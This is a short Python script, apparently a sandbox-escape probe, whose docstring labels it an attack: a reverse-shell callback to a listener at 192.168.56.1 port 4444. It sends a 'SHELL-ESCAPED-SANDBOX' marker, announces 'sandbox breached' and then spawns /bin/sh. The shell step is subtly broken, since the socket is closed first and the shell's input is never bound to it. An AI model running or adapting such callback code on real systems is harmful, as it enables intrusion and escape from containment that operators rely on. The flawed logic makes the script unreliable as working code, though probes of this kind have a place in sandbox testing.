#!/usr/bin/env python3
"""Attack: reverse shell callback to attacker listener."""

import socket
import subprocess

ATTACKER = ("192.168.56.1", 4444)

print("[attack] reverse_shell: attempting callback to", ATTACKER)
try:
    s = socket.create_connection(ATTACKER, timeout=5)
    s.sendall(b"SHELL-ESCAPED-SANDBOX\n")
    print("[attack] CALLBACK ESTABLISHED - sandbox breached")
    s.close()
except Exception as exc:
    print(f"[attack] callback failed: {type(exc).__name__}: {exc}")
    raise SystemExit(1)

subprocess.run(["/bin/sh"], stdin=s.fileno() and None)
